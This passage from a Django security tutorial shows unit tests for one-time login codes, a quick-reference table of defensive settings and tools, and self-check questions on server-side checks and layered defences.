        self.assertNotContains(self.client.get(self.page), self.second.secret)
        self.assertRedirects(
            self.enter(codes.code_for(self.second.secret, self.step + 1)), reverse("desk:list")
        )

    def test_a_code_works_once(self):
        code = codes.code_for(self.second.secret, self.step)
        self.assertEqual(self.enter(code).status_code, 302)
        self.assertContains(self.enter(code), "used already")

    def test_five_guesses(self):
        for _ in range(5):
            self.enter("000000")
        self.assertEqual(self.enter(codes.code_for(self.second.secret, self.step)).status_code, 200)
```

The middleware asks the database one more question on each page, so the two tests that count questions need a number that's one higher.

What's left for you to decide: what happens when somebody loses their phone? Here, an admin deletes the row, after making sure who's asking. That conversation is now the weakest point, and attackers know it.
:::

## Quick reference

| Task | How |
|---|---|
| Your own SQL, safely | `cursor.execute("… WHERE id = %s", [pk])` |
| Limit password guesses for all doors | your own backend in `AUTHENTICATION_BACKENDS` |
| Stop, and ask no other backend | `raise PermissionDenied` in `authenticate` |
| What pages may load | `SECURE_CSP` and `ContentSecurityPolicyMiddleware` |
| Only watch at first | `SECURE_CSP_REPORT_ONLY` |
| Another policy for one view | `@csp_override({...})` from `django.views.decorators.csp` |
| Known holes in packages | `uv run --with pip-audit pip-audit` |
| Settings for the real site | `manage.py check --deploy` |
| Check a redirect | `url_has_allowed_host_and_scheme(url, allowed_hosts={…})` |
| A real server in a test | `LiveServerTestCase`, `self.live_server_url` |

## Self-check

**Q1.** The button "Give me the next one" is only shown to agents. Why isn't that enough?

:::answer
The button is only a picture of the address. Eve can send the form herself, with ten lines of Python. What a page shows is for comfort. What the view checks is security.
:::

**Q2.** You have a Content Security Policy. Can you stop escaping?

:::answer
No. The policy stops scripts, but Eve could still put a form into the page that looks like yours, or text that seems to come from an agent. And a mistake in the policy would open everything at once. Each layer is there for the day when the other one fails.
:::

**Q3.** All ten attacks fail. Is the site secure?

:::answer
It's safe from these ten, as Eve does them. That's worth a lot, and it isn't everything. She may have an eleventh. So you also need logs that show something is going on, backups in case it goes wrong (D18), and packages that are up to date.
:::

> [!CHECK]
> You're done with D13 when `attack.py` says 10 of 10 for the weak copy and 0 of 10 for yours, and the tests keep it that way. Delete the weak copy. Next, other programs want to use Emberdesk: [D14, an API for other programs](/tracks/django/d14-json-api).
